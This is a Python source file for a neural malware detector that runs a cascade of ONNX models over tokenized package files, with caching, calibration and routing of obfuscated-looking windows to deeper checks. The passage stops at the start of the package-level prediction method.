"""
PackGuard Stage 2 v7.1 — Speculative Two-Tier Neural Cascade Engine (`Nano-Scout` + `Beast-Verifier`),
Exact BPE Token Windowing, In-RAM Window Hash Cache, Prototype Bank & 18-Probe Self-Test.

Guarantees:
  - 100% Pure Neural verdicts (`rules_override: False`) — zero regex or allowlist verdict overrides.
  - Real ModernBERT BPE tokenizer (`tokenizers` Rust library) with exact `<= 512` token slicing.
  - Speculative Cascade:
      * Tier 1 (`Nano-Scout`, 4L x 384d fused RoPE): scans all package windows in milliseconds.
        Exits immediately on confident clean benign (`max_p < tau_scout_low`) OR non-obfuscated
        slam-dunk plaintext malware (`max_p >= tau_scout_high`), routing grey-zone and
        de-obfuscated/minified/hook packages to Tier 2.
      * Tier 2 (`Beast-Verifier`, 12L x 768d pretrained ModernBERT + `NeedleAttentionMIL` +
        `prototype_bank.npz`): verifies ambiguous, trojanized, `T4`, and `_0x` windows deeply.
  - Bounded in-RAM SHA-256 token-window cache (capped well below 3 GB total RSS).
"""

import argparse
import hashlib
import json
import math
import os
import sys
import time
from collections import OrderedDict
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

if "torch" not in sys.modules:
    os.environ["CUDA_VISIBLE_DEVICES"] = ""

V71_DIR = Path(__file__).resolve().parent
if str(V71_DIR) not in sys.path:
    sys.path.insert(0, str(V71_DIR))

import numpy as np
import onnxruntime as ort
from tokenizers import Tokenizer

from metrics_v8 import (
    PKG_TYPE_LABELS,
    TACTIC_LABELS,
    compute_prototype_similarity_features,
    risk_level_from_prob,
    score_package_mil_logit,
    score_package_with_mil_weights,
)
from record_builder import build_package_windows_with_meta, package_dir_to_record

DEFAULT_MODEL_DIR = V71_DIR / "model_int8"
DEFAULT_SCOUT_NAME = "packguard_v8_scout_int8.onnx"
DEFAULT_BEAST_NAME = "packguard_v8_beast_int8.onnx"
DEFAULT_TITAN_NAME = "packguard_v8_judge_int8.onnx"
DEFAULT_PROTO_NAME = "prototype_bank.npz"
DEFAULT_MAX_LENGTH = 512
DEFAULT_MAX_WINDOWS = 96


def _softmax_rows(logits: np.ndarray) -> np.ndarray:
    shifted = logits - np.max(logits, axis=-1, keepdims=True)
    exps = np.exp(shifted)
    return exps / np.sum(exps, axis=-1, keepdims=True)


def _sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for block in iter(lambda: fh.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


def _is_obf_or_decoded_eval_window(win_text: str, win_meta_item: Dict[str, Any]) -> bool:
    """Routes decoded / `_0x` / `eval(` / `Function(` windows to deep Tier-2 inspection."""
    if win_meta_item.get("has_decoded") or win_meta_item.get("is_decoded_blob") or "[DECODED_LITERALS]" in win_text[:240] or "[DECODED_PAYLOAD]" in win_text[:240]:
        return True
    if "_0x" in win_text or "eval(" in win_text:
        return True
    if "Function(" in win_text and ("fromCharCode" in win_text or "base64" in win_text or "hex" in win_text):
        return True
    return False


def _summarize_pkg_type(pt_logits: Optional[np.ndarray]) -> Tuple[str, float, List[Dict[str, Any]]]:
    if pt_logits is None or len(pt_logits) == 0 or pt_logits.shape[1] < len(PKG_TYPE_LABELS):
        return "utility_library", 0.0, []
    probs = _softmax_rows(pt_logits[:, : len(PKG_TYPE_LABELS)]).mean(axis=0)
    order = np.argsort(probs)[::-1]
    top3 = [{"type": PKG_TYPE_LABELS[int(i)], "confidence": round(float(probs[int(i)]), 4)} for i in order[:3]]
    top_i = int(order[0])
    return PKG_TYPE_LABELS[top_i], round(float(probs[top_i]), 4), top3


_PKG_TYPE_META_CUES: Tuple[Tuple[str, Tuple[str, ...]], ...] = (
    ("cli_tool", ("cli", "bin:", "command-line", "commander", "yargs", "inquirer", "terminal", "argv")),
    ("web_frontend_ui", ("react", "vue", "svelte", "angular", "frontend", "dom", "css", "tailwind", "component", "ui", "browser")),
    ("backend_api_server", ("express", "fastify", "koa", "nestjs", "server", "http", "graphql", "rest", "middleware", "router")),
    ("build_bundler_tool", ("webpack", "vite", "rollup", "esbuild", "babel", "typescript", "tsc", "bundler", "compiler", "transpiler", "plugin")),
    ("data_parser_db", ("parser", "sqlite", "postgres", "mysql", "mongodb", "redis", "orm", "sql", "yaml", "csv", "xml", "json", "schema")),
    ("crypto_web3", ("web3", "ethers", "solana", "wallet", "ethereum", "blockchain", "crypto", "bip39", "secp256k1")),
    ("native_system_fs", ("node-gyp", "prebuild", "ffi", "napi", "filesystem", "glob", "rimraf", "chokidar", "pty", "spawn")),
    ("auth_security", ("oauth", "jwt", "auth", "passport", "bcrypt", "argon2", "encryption", "tls", "saml", "csrf")),
    ("testing_linter", ("jest", "vitest", "mocha", "chai", "eslint", "prettier", "lint", "test", "coverage", "cypress", "playwright")),
    ("sdk_api_client", ("sdk", "client", "axios", "api-client", "stripe", "aws-sdk", "sendgrid", "twilio")),
)


def _fuse_pkg_type_with_metadata(
    pt_logits: Optional[np.ndarray],
    meta_summary: str = "",
    any_inst: bool = False,
) -> Tuple[str, float, List[Dict[str, Any]]]:
    """Fuses neural `pkg_type` probabilities with `package.json` metadata cues (display-only, never alters malware scores)."""
    if pt_logits is None or len(pt_logits) == 0 or pt_logits.shape[1] < len(PKG_TYPE_LABELS):
        neural_probs = np.zeros((len(PKG_TYPE_LABELS),), dtype=np.float64)
        neural_probs[PKG_TYPE_LABELS.index("utility_library")] = 1.0
    else:
        neural_probs = _softmax_rows(pt_logits[:, : len(PKG_TYPE_LABELS)]).mean(axis=0).astype(np.float64)

    ms = (meta_summary or "").lower()
    if ms:
        meta_vec = np.zeros((len(PKG_TYPE_LABELS),), dtype=np.float64)
        hits = 0
        for label, cues in _PKG_TYPE_META_CUES:
            cnt = sum(1 for c in cues if c in ms)
            if cnt > 0:
                idx = PKG_TYPE_LABELS.index(label)
                meta_vec[idx] += float(cnt)
                hits += cnt
        if any_inst and ("install" in ms or "prebuild" in ms):
            meta_vec[PKG_TYPE_LABELS.index("installer_loader")] += 0.5
        if hits >= 1 and meta_vec.sum() > 0:
            meta_probs = meta_vec / meta_vec.sum()
            fused = 0.55 * neural_probs + 0.45 * meta_probs
            order = np.argsort(fused)[::-1]
            top3 = [{"type": PKG_TYPE_LABELS[int(i)], "confidence": round(float(fused[int(i)]), 4)} for i in order[:3]]
            top_i = int(order[0])
            return PKG_TYPE_LABELS[top_i], round(float(fused[top_i]), 4), top3

    order = np.argsort(neural_probs)[::-1]
    top3 = [{"type": PKG_TYPE_LABELS[int(i)], "confidence": round(float(neural_probs[int(i)]), 4)} for i in order[:3]]
    top_i = int(order[0])
    return PKG_TYPE_LABELS[top_i], round(float(neural_probs[top_i]), 4), top3


def _make_verdict_extras(
    prob: float,
    threshold: float,
    beast_prob: Optional[float] = None,
    titan_prob: Optional[float] = None,
    top_win_text: str = "",
    win_emb_row: Optional[np.ndarray] = None,
    proto_bank: Optional[Dict[str, np.ndarray]] = None,
) -> Dict[str, Any]:
    disagreement = round(abs(float(beast_prob) - float(titan_prob)), 4) if (beast_prob is not None and titan_prob is not None) else 0.0
    if prob >= max(float(threshold), 0.60):
        band = "MALICIOUS"
    elif prob < min(float(threshold), 0.40) and disagreement <= 0.45:
        band = "SAFE"
    else:
        band = "REVIEW"
    preview = " ".join(str(top_win_text or "").split())[:220]
    proto_diff = 0.0
    if win_emb_row is not None and proto_bank is not None:
        try:
            proto_diff = round(float(compute_prototype_similarity_features(win_emb_row[None, :], proto_bank)[0, 4]), 4)
        except Exception:
            proto_diff = 0.0
    return {
        "verdict_band": band,
        "tier_disagreement": disagreement,
        "top_window_preview": preview,
        "proto_sim_diff": proto_diff,
    }


class _BoundedWindowCache:
    """In-RAM LRU cache of token-window inference outputs capped at `max_entries`."""

    def __init__(self, max_entries: int = 32_000):
        self.max_entries = max_entries
        self._store: "OrderedDict[Tuple[str, bytes], Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]]" = OrderedDict()

    @staticmethod
    def key_for(model_tag: str, token_ids: List[int]) -> Tuple[str, bytes]:
        arr = np.asarray(token_ids, dtype=np.int32)
        return (model_tag, hashlib.blake2b(arr.tobytes(), digest_size=16).digest())

    def get(self, key: Tuple[str, bytes]) -> Optional[Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]]:
        val = self._store.get(key)
        if val is not None:
            self._store.move_to_end(key)
        return val

    def put(self, key: Tuple[str, bytes], val: Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]) -> None:
        self._store[key] = val
        self._store.move_to_end(key)
        if len(self._store) > self.max_entries:
            self._store.popitem(last=False)


class PackGuardStage2Model:
    """
    Pure neural Two-Tier Speculative Cascade (`Nano-Scout` + `Beast-Verifier`) CPU ONNX filter.
    Drop-in compatible with `packguard-cli --stage2` and `stage2_scan_folder.py`.
    """

    def __init__(
        self,
        model_dir: Optional[Path] = None,
        threshold: Optional[float] = None,
        threads: int = 4,
        max_length: int = DEFAULT_MAX_LENGTH,
        max_windows: int = DEFAULT_MAX_WINDOWS,
        enable_cache: bool = True,
        cache_max_entries: int = 128_000,
    ):
        self.model_dir = Path(model_dir) if model_dir is not None else DEFAULT_MODEL_DIR
        self.max_length = int(max_length)
        self.max_windows = int(max_windows)
        self.threads = max(1, int(threads))
        self._cache = _BoundedWindowCache(cache_max_entries) if enable_cache else None

        tok_path = self._resolve_tokenizer_path(self.model_dir)
        self.tokenizer_path = tok_path
        self.tokenizer = Tokenizer.from_file(str(tok_path))
        # Keep tokenizer untruncated during full-file encoding in `build_package_windows_with_meta`
        # so multi-window files are sliced into exact <=512 token windows instead of chopped at token 512.
        self.tokenizer.no_truncation()
        pad_id = self.tokenizer.token_to_id("[PAD]")
        self.pad_id = int(pad_id) if pad_id is not None else 50283
        self.tokenizer.no_padding()

        scout_path, beast_path = self._resolve_cascade_paths(self.model_dir)
        self.scout_path = scout_path
        self.beast_path = beast_path
        self.onnx_path = beast_path if beast_path is not None else scout_path
        assert self.onnx_path is not None

        self.scout_session = self._make_session(scout_path) if scout_path is not None else None
        self.beast_session = self._make_session(beast_path) if beast_path is not None else None
        if self.scout_session is None:
            self.scout_session = self.beast_session
            self.scout_path = self.beast_path

        assert self.scout_session is not None
        self.scout_inputs = [i.name for i in self.scout_session.get_inputs()]
        self.scout_outputs = [o.name for o in self.scout_session.get_outputs()]
        self.scout_has_tactic = len(self.scout_outputs) >= 2

        if self.beast_session is not None and self.beast_session is not self.scout_session:
            self.beast_inputs = [i.name for i in self.beast_session.get_inputs()]
            self.beast_outputs = [o.name for o in self.beast_session.get_outputs()]
            self.has_tactic_head = len(self.beast_outputs) >= 2
            self.has_win_emb = len(self.beast_outputs) >= 3
        else:
            self.beast_session = self.scout_session
            self.beast_inputs = self.scout_inputs
            self.beast_outputs = self.scout_outputs
            self.has_tactic_head = self.scout_has_tactic
            self.has_win_emb = len(self.beast_outputs) >= 3

        self.session = self.beast_session
        self.input_names = self.beast_inputs
        self.output_names = self.beast_outputs

        self.proto_bank = self._load_proto_bank(self.model_dir)
        cal = self._load_calibration(threshold)
        self.threshold = float(cal["threshold"])
        self.mil_cfg = cal.get("mil_aggregator")
        cascade_cfg = cal.get("cascade") or {}
        self.max_windows = int(cascade_cfg.get("max_windows", max_windows))
        self.max_k_beast = int(cascade_cfg.get("max_k_beast", 6))
        self.cascade_enabled = bool(
            cascade_cfg.get("enabled", True) and self.scout_session is not self.beast_session
        )
        self.tau_scout_low = float(cascade_cfg.get("tau_scout_low", 0.015))
        self.tau_scout_high = float(cascade_cfg.get("tau_scout_high", 1.01))
        self.scout_low_margin = float(cascade_cfg.get("scout_low_margin", -999.0))
        self.scout_high_margin = float(cascade_cfg.get("scout_high_margin", 999.0))
        self.scout_max_spread = float(cascade_cfg.get("scout_max_spread", 2.5))
        self.scout_temp = float(cascade_cfg.get("scout_temperature", 1.0))
        self.scout_bias = float(cascade_cfg.get("scout_bias", 0.0))

        self.beast_fast_ben_enabled = bool(cascade_cfg.get("beast_fast_ben_enabled", True))
        self.beast_fast_ben_margin = float(cascade_cfg.get("beast_fast_ben_margin", -3.0))
        self.beast_top1_mal_prob = float(cascade_cfg.get("beast_top1_mal_prob", 0.88))

        self.tier3_cfg = cascade_cfg.get("tier3") or {}
        titan_path = self._resolve_titan_path(self.model_dir)
        self.titan_path = titan_path
        self.titan_session: Optional[ort.InferenceSession] = None
        self.titan_inputs: List[str] = []
        self.titan_outputs: List[str] = []
        if titan_path is not None and titan_path != self.beast_path and titan_path != self.scout_path:
            titan_arena = bool(self.tier3_cfg.get("titan_cpu_mem_arena", True))
            self.titan_session = self._make_session(titan_path, enable_mem_arena=titan_arena)
            self.titan_inputs = [i.name for i in self.titan_session.get_inputs()]
            self.titan_outputs = [o.name for o in self.titan_session.get_outputs()]
        self.tier3_enabled = bool(self.tier3_cfg.get("enabled", False) and self.titan_session is not None)
        self.judge_low = float(self.tier3_cfg.get("judge_low", 0.30))
        self.judge_high = float(self.tier3_cfg.get("judge_high", 0.72))
        self.max_k_judge = int(self.tier3_cfg.get("max_k_judge", 2))
        self.judge_decisive_low = float(self.tier3_cfg.get("judge_decisive_low", 0.15))
        self.judge_decisive_high = float(self.tier3_cfg.get("judge_decisive_high", 0.85))

    def _make_session(self, onnx_path: Path, enable_mem_arena: bool = True) -> ort.InferenceSession:
        sess_opts = ort.SessionOptions()
        sess_opts.intra_op_num_threads = self.threads
        sess_opts.inter_op_num_threads = 1
        sess_opts.enable_cpu_mem_arena = bool(enable_mem_arena)
        sess_opts.enable_mem_pattern = True
        sess_opts.graph_optimization_level = ort.GraphOptimizationLevel.ORT_ENABLE_ALL
        return ort.InferenceSession(
            str(onnx_path),
            sess_options=sess_opts,
            providers=["CPUExecutionProvider"],
        )

    @staticmethod
    def _resolve_titan_path(model_dir: Path) -> Optional[Path]:
        if model_dir.is_file():
            return None
        tp = model_dir / DEFAULT_TITAN_NAME
        if tp.is_file():
            return tp
        for pat in ("*judge*.onnx", "*titan*.onnx"):
            for p in sorted(model_dir.glob(pat)):
                return p
        return None

    @staticmethod
    def _resolve_cascade_paths(model_dir: Path) -> Tuple[Optional[Path], Optional[Path]]:
        if model_dir.is_file() and model_dir.suffix == ".onnx":
            return None, model_dir
        scout_p = model_dir / DEFAULT_SCOUT_NAME
        beast_p = model_dir / DEFAULT_BEAST_NAME
        if scout_p.is_file() and beast_p.is_file():
            return scout_p, beast_p
        if beast_p.is_file():
            return None, beast_p
        if scout_p.is_file():
            return scout_p, None
        onnx_files = sorted(p for p in model_dir.glob("*.onnx") if "titan" not in p.name.lower()) if model_dir.is_dir() else []
        if len(onnx_files) >= 2:
            sc = [p for p in onnx_files if "scout" in p.name.lower()]
            bs = [p for p in onnx_files if "beast" in p.name.lower()]
            return (sc[0] if sc else onnx_files[0]), (bs[0] if bs else onnx_files[-1])
        if onnx_files:
            return None, onnx_files[0]
        raise FileNotFoundError(
            f"No Stage 2 v7.3 ONNX model found in {model_dir}. "
            f"Run install_model.sh / install_model.ps1 or pass --model-dir."
        )

    @staticmethod
    def _resolve_tokenizer_path(model_dir: Path) -> Path:
        search_dirs = [
            model_dir if model_dir.is_dir() else model_dir.parent,
            V71_DIR / "model_int8",
            V71_DIR / "checkpoints",
            V71_DIR.parent / "v7" / "model_int8",
            V71_DIR.parent / "v6" / "model_int8",
        ]
        for d in search_dirs:
            cand = d / "tokenizer.json"
            if cand.is_file():
                return cand
        raise FileNotFoundError(
            f"Real ModernBERT tokenizer.json not found in {model_dir}. "
            f"Stage 2 v7.3 strictly requires the real ModernBERT tokenizer."
        )

    @staticmethod
    def _load_proto_bank(model_dir: Path) -> Optional[Dict[str, np.ndarray]]:
        base_dir = model_dir if model_dir.is_dir() else model_dir.parent
        for cand in (base_dir / DEFAULT_PROTO_NAME, V71_DIR / "model_int8" / DEFAULT_PROTO_NAME):
            if cand.is_file():
                try:
                    data = np.load(str(cand))
                    out = {
                        "P_mal": np.asarray(data["P_mal"], dtype=np.float32),
                        "P_ben": np.asarray(data["P_ben"], dtype=np.float32),
                    }
                    if "T_mal" in data and "T_ben" in data:
                        out["T_mal"] = np.asarray(data["T_mal"], dtype=np.float32)
                        out["T_ben"] = np.asarray(data["T_ben"], dtype=np.float32)
                    return out
                except Exception:
                    pass
        return None

    def _load_calibration(self, override: Optional[float]) -> Dict[str, Any]:
        out: Dict[str, Any] = {"threshold": 0.50, "mil_aggregator": None, "cascade": {}}
        base_dir = self.model_dir if self.model_dir.is_dir() else self.model_dir.parent
        for cand in (base_dir / "best_threshold.json", V71_DIR / "best_threshold.json"):
            if cand.is_file():
                try:
                    data = json.loads(cand.read_text(encoding="utf-8"))
                    for key in ("threshold", "best_threshold", "optimal_threshold"):
                        if key in data:
                            out["threshold"] = float(data[key])
                            break
                    if isinstance(data.get("mil_aggregator"), dict):
                        out["mil_aggregator"] = data["mil_aggregator"]
                    if isinstance(data.get("cascade"), dict):
                        out["cascade"] = data["cascade"]
                    break
                except Exception:
                    pass
        if override is not None:
            out["threshold"] = float(override)
        return out

    def _run_onnx_tokens_batch(
        self,
        session: ort.InferenceSession,
        model_tag: str,
        input_names: List[str],
        output_names: List[str],
        token_ids_list: List[List[int]],
        batch_size: int = 24,
        include_tactics: bool = True,
        include_emb: bool = False,
        include_pkg_type: bool = True,
    ) -> Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]:
        n = len(token_ids_list)
        out_set = set(output_names)
        want_tac = bool(include_tactics and ("tactic_logits" in out_set or len(output_names) >= 2))
        want_pt = bool(include_pkg_type and ("pkg_type_logits" in out_set))
        want_emb = bool(include_emb and ("win_emb" in out_set))
        if n == 0:
            return (
                np.zeros((0, 2), dtype=np.float32),
                (np.zeros((0, 8), dtype=np.float32) if want_tac else None),
                (np.zeros((0, 64), dtype=np.float32) if want_emb else None),
                (np.zeros((0, len(PKG_TYPE_LABELS)), dtype=np.float32) if want_pt else None),
            )

        bin_out = np.empty((n, 2), dtype=np.float32)
        tac_out = np.empty((n, 8), dtype=np.float32) if want_tac else None
        emb_out = np.empty((n, 64), dtype=np.float32) if want_emb else None
        pt_out = np.empty((n, len(PKG_TYPE_LABELS)), dtype=np.float32) if want_pt else None

        miss_idx: List[int] = []
        miss_keys: List[Optional[Tuple[str, bytes]]] = []
        seen_toks: Dict[Tuple[int, ...], int] = {}
        dup_map: List[Tuple[int, int]] = []
        for idx, ids in enumerate(token_ids_list):
            if self._cache is not None:
                k = self._cache.key_for(model_tag, ids)
                hit = self._cache.get(k)
                if (
                    hit is not None
                    and (not want_tac or hit[1] is not None)
                    and (not want_emb or hit[2] is not None)
                    and (not want_pt or hit[3] is not None)
                ):
                    bin_out[idx] = hit[0]
                    if want_tac and tac_out is not None and hit[1] is not None:
                        tac_out[idx] = hit[1]
                    if want_emb and emb_out is not None and hit[2] is not None:
                        emb_out[idx] = hit[2]
                    if want_pt and pt_out is not None and hit[3] is not None:
                        pt_out[idx] = hit[3]
                    continue
            else:
                k = None
            t_key = tuple(ids[: self.max_length])
            first_i = seen_toks.get(t_key)
            if first_i is not None:
                dup_map.append((idx, first_i))
                continue
            seen_toks[t_key] = idx
            miss_keys.append(k)
            miss_idx.append(idx)

        if not miss_idx:
            for dup_i, src_i in dup_map:
                bin_out[dup_i] = bin_out[src_i]
                if want_tac and tac_out is not None:
                    tac_out[dup_i] = tac_out[src_i]
                if want_emb and emb_out is not None:
                    emb_out[dup_i] = emb_out[src_i]
                if want_pt and pt_out is not None:
                    pt_out[dup_i] = pt_out[src_i]
            return bin_out, tac_out, emb_out, pt_out

        req_outputs = [output_names[0]]
        tac_name = "tactic_logits" if "tactic_logits" in out_set else (output_names[1] if len(output_names) >= 2 else "")
        if want_tac and tac_name:
            req_outputs.append(tac_name)
        if want_pt:
            req_outputs.append("pkg_type_logits")
        if want_emb:
            req_outputs.append("win_emb")
        pos_map = {nm: pos for pos, nm in enumerate(req_outputs)}

        # Length-bucketed micro-batching avoids padding 60-token windows to 512 tokens
        buckets: Tuple[List[int], List[int], List[int], List[int]] = ([], [], [], [])
        for orig_i in miss_idx:
            ln = min(self.max_length, len(token_ids_list[orig_i]))
            if ln <= 96:
                buckets[0].append(orig_i)
            elif ln <= 192:
                buckets[1].append(orig_i)
            elif ln <= 320:
                buckets[2].append(orig_i)
            else:
                buckets[3].append(orig_i)
        sub_bs = max(1, min(batch_size, 8))
        key_map = {orig_i: k for orig_i, k in zip(miss_idx, miss_keys)}
        for b_list in buckets:
            if not b_list:
                continue
            b_list.sort(key=lambda i: len(token_ids_list[i]))
            for start in range(0, len(b_list), sub_bs):
                batch_idx = b_list[start : start + sub_bs]
                bsz = len(batch_idx)
                max_len = max(2, min(self.max_length, max(len(token_ids_list[i]) for i in batch_idx)))

                input_ids = np.full((bsz, max_len), self.pad_id, dtype=np.int64)
                attention_mask = np.zeros((bsz, max_len), dtype=np.int64)
                for row, orig_i in enumerate(batch_idx):
                    ids = token_ids_list[orig_i]
                    L = min(len(ids), max_len)
                    input_ids[row, :L] = ids[:L]
                    attention_mask[row, :L] = 1

                ort_inputs = {input_names[0]: input_ids, input_names[1]: attention_mask}
                outputs = session.run(req_outputs, ort_inputs)
                b_logits = outputs[0]
                t_logits = outputs[pos_map[tac_name]] if (want_tac and tac_name in pos_map) else None
                p_logits = outputs[pos_map["pkg_type_logits"]] if (want_pt and "pkg_type_logits" in pos_map) else None
                w_embs = outputs[pos_map["win_emb"]] if (want_emb and "win_emb" in pos_map) else None

                for row, orig_i in enumerate(batch_idx):
                    b_row = b_logits[row]
                    t_row = t_logits[row] if t_logits is not None else None
                    e_row = w_embs[row] if w_embs is not None else None
                    p_row = p_logits[row] if p_logits is not None else None
                    bin_out[orig_i] = b_row
                    if want_tac and tac_out is not None and t_row is not None:
                        tac_out[orig_i] = t_row
                    if want_emb and emb_out is not None and e_row is not None:
                        emb_out[orig_i] = e_row
                    if want_pt and pt_out is not None and p_row is not None:
                        pt_out[orig_i] = p_row
                    c_key = key_map.get(orig_i)
                    if self._cache is not None and c_key is not None:
                        self._cache.put(
                            c_key,
                            (
                                b_row.copy(),
                                None if t_row is None else t_row.copy(),
                                None if e_row is None else e_row.copy(),
                                None if p_row is None else p_row.copy(),
                            ),
                        )

        for dup_i, src_i in dup_map:
            bin_out[dup_i] = bin_out[src_i]
            if want_tac and tac_out is not None:
                tac_out[dup_i] = tac_out[src_i]
            if want_emb and emb_out is not None:
                emb_out[dup_i] = emb_out[src_i]
            if want_pt and pt_out is not None:
                pt_out[dup_i] = pt_out[src_i]

        return bin_out, tac_out, emb_out, pt_out

    def _ensure_token_ids(
        self, windows: List[str], win_meta: List[Dict[str, Any]]
    ) -> List[List[int]]:
        if win_meta and len(win_meta) == len(windows) and all("token_ids" in m for m in win_meta):
            return [m["token_ids"][: self.max_length] for m in win_meta]
        encs = self.tokenizer.encode_batch(windows)
        return [e.ids[: self.max_length] for e in encs]

    def _score_windows_logits_batch(
        self,
        texts: List[str],
        batch_size: int = 24,
        include_tactics: bool = False,
        use_scout: bool = False,
    ) -> Tuple[np.ndarray, Optional[np.ndarray]]:
        if not texts:
            return np.zeros((0, 2), dtype=np.float32), (np.zeros((0, 8), dtype=np.float32) if include_tactics else None)
        encs = self.tokenizer.encode_batch(texts)
        tok_ids = [e.ids[: self.max_length] for e in encs]
        sess = self.scout_session if use_scout else self.beast_session
        in_names = self.scout_inputs if use_scout else self.beast_inputs
        out_names = self.scout_outputs if use_scout else self.beast_outputs
        tag = "scout" if use_scout else "beast"
        assert sess is not None
        b, t, _, _ = self._run_onnx_tokens_batch(
            sess, tag, in_names, out_names, tok_ids,
            batch_size=batch_size, include_tactics=include_tactics, include_emb=False, include_pkg_type=False,
        )
        return b, t

    def _scout_prob_from_logits(self, s_logits: np.ndarray) -> float:
        lg = float(np.max(s_logits[:, 1] - s_logits[:, 0]))
        z = max(-30.0, min(30.0, (lg - self.scout_bias) / max(self.scout_temp, 1e-3)))
        return float(1.0 / (1.0 + math.exp(-z)))

    def _can_scout_benign_exit(self, s_bin: np.ndarray, any_obf: bool, any_inst: bool) -> bool:
        """Recall-safe Tier-1 benign exit with window-disagreement guard."""
        if any_obf or any_inst or len(s_bin) == 0:
            return False
        margins = s_bin[:, 1] - s_bin[:, 0]
        max_m = float(np.max(margins))
        if self.scout_low_margin > -900.0:
            if max_m >= self.scout_low_margin:
                return False
        else:
            s_max = float(np.max(_softmax_rows(s_bin)[:, 1]))
            if s_max >= self.tau_scout_low:
                return False
        if len(margins) >= 2 and (max_m - float(np.median(margins))) > self.scout_max_spread:
            return False
        return True

    def _select_tier3_indices(
        self,
        beast_logits: np.ndarray,
        windows: List[str],
        win_meta: List[Dict[str, Any]],
        max_k: int = 2,
    ) -> List[int]:
        w = len(windows)
        margins = beast_logits[:, 1] - beast_logits[:, 0]
        ranked = sorted(range(w), key=lambda i: float(margins[i]), reverse=True)
        if w <= max_k:
            return ranked
        chosen: List[int] = list(ranked[:1])
        for idx in ranked[1:]:
            if len(chosen) >= max_k:
                break
            if win_meta[idx].get("is_install") or _is_obf_or_decoded_eval_window(windows[idx], win_meta[idx]):
                chosen.append(idx)
        for idx in ranked[1:]:
            if len(chosen) >= max_k:
                break
            if idx not in chosen:
                chosen.append(idx)
        return chosen

    def _run_tier3_sequential(
        self,
        beast_prob: float,
        b_bin: np.ndarray,
        sub_toks: List[List[int]],
        sub_meta: List[Dict[str, Any]],
        sub_wins: List[str],
        batch_size: int = 24,
    ) -> Tuple[float, np.ndarray, Optional[np.ndarray], Optional[np.ndarray], List[Dict[str, Any]]]:
        """Deterministic Deep-Judge: scores top window first, early-stops only on decisive score (no wall-clock timeouts)."""
        assert self.titan_session is not None
        sel_j = self._select_tier3_indices(b_bin, sub_wins, sub_meta, max_k=self.max_k_judge)
        t_bin0, t_tac0, t_emb0, t_pt0 = self._run_onnx_tokens_batch(
            self.titan_session, "titan", self.titan_inputs, self.titan_outputs,
            [sub_toks[sel_j[0]]], batch_size=1, include_tactics=True, include_emb=True, include_pkg_type=True,
        )
        p_t3 = self._fuse_tier3_prob(beast_prob, t_bin0, t_emb0)
        if (
            len(sel_j) <= 1
            or p_t3 <= self.judge_decisive_low
            or p_t3 >= self.judge_decisive_high
        ):
            return p_t3, t_bin0, t_tac0, t_pt0, [sub_meta[sel_j[0]]]

        rest_toks = [sub_toks[i] for i in sel_j[1:]]
        t_bin1, t_tac1, t_emb1, t_pt1 = self._run_onnx_tokens_batch(
            self.titan_session, "titan", self.titan_inputs, self.titan_outputs,
            rest_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
        )
        t_bin = np.concatenate([t_bin0, t_bin1], axis=0)
        t_emb = np.concatenate([t_emb0, t_emb1], axis=0) if (t_emb0 is not None and t_emb1 is not None) else t_emb0
        t_tac = np.concatenate([t_tac0, t_tac1], axis=0) if (t_tac0 is not None and t_tac1 is not None) else t_tac0
        t_pt = np.concatenate([t_pt0, t_pt1], axis=0) if (t_pt0 is not None and t_pt1 is not None) else t_pt0
        p_t3 = self._fuse_tier3_prob(beast_prob, t_bin, t_emb)
        return p_t3, t_bin, t_tac, t_pt, [sub_meta[i] for i in sel_j]

    def _fuse_tier3_prob(
        self,
        beast_prob: float,
        t_bin: np.ndarray,
        t_emb: Optional[np.ndarray],
    ) -> float:
        p_clip = min(1.0 - 1e-6, max(1e-6, float(beast_prob)))
        z_beast = math.log(p_clip / (1.0 - p_clip))
        tm = np.sort((t_bin[:, 1] - t_bin[:, 0]).astype(np.float64))[::-1]
        t_top1 = float(tm[0])
        t_top2 = float(tm[1]) if len(tm) >= 2 else t_top1
        t_pdiff = 0.0
        if t_emb is not None and self.proto_bank and "T_mal" in self.proto_bank and "T_ben" in self.proto_bank:
            t_proto_only = {"P_mal": self.proto_bank["T_mal"], "P_ben": self.proto_bank["T_ben"]}
            pf = compute_prototype_similarity_features(t_emb, t_proto_only)
            t_pdiff = float(np.max(pf[:, 4]))
        cfg = self.tier3_cfg
        z_fuse = (
            float(cfg.get("w_beast", 0.5)) * z_beast
            + float(cfg.get("w_titan_top1", 0.5)) * t_top1
            + float(cfg.get("w_titan_top2", 0.0)) * t_top2
            + float(cfg.get("w_titan_proto_diff", 0.0)) * t_pdiff
            + float(cfg.get("fuse_bias", 0.0))
        )
        cal_z = (z_fuse - float(cfg.get("cal_bias", 0.0))) / max(float(cfg.get("cal_temp", 1.0)), 1e-3)
        cal_z = max(-30.0, min(30.0, cal_z))
        return float(1.0 / (1.0 + math.exp(-cal_z)))

    def _select_tier2_indices(
        self,
        scout_logits: np.ndarray,
        windows: List[str],
        win_meta: List[Dict[str, Any]],
        max_k: int = 10,
    ) -> List[int]:
        w = len(windows)
        if w <= max_k:
            return list(range(w))
        margins = scout_logits[:, 1] - scout_logits[:, 0]
        ranked = sorted(range(w), key=lambda i: float(margins[i]), reverse=True)
        chosen: List[int] = []
        # Reserve top-3 highest-risk Scout windows first, then pin install & #decoded windows
        for idx in ranked[: min(3, max_k)]:
            chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen and (
                win_meta[idx].get("is_install") or "#decoded" in str(win_meta[idx].get("file", ""))
            ):
                chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen and (
                idx == 0 or _is_obf_or_decoded_eval_window(windows[idx], win_meta[idx])
            ):
                chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen:
                chosen.append(idx)
        # Keep highest-risk Scout windows at front so Beast top-2 fast exit inspects them first
        chosen.sort(key=lambda i: float(margins[i]), reverse=True)
        return chosen

    def predict_record_detailed(self, record: Dict[str, Any], batch_size: int = 24) -> Dict[str, Any]:
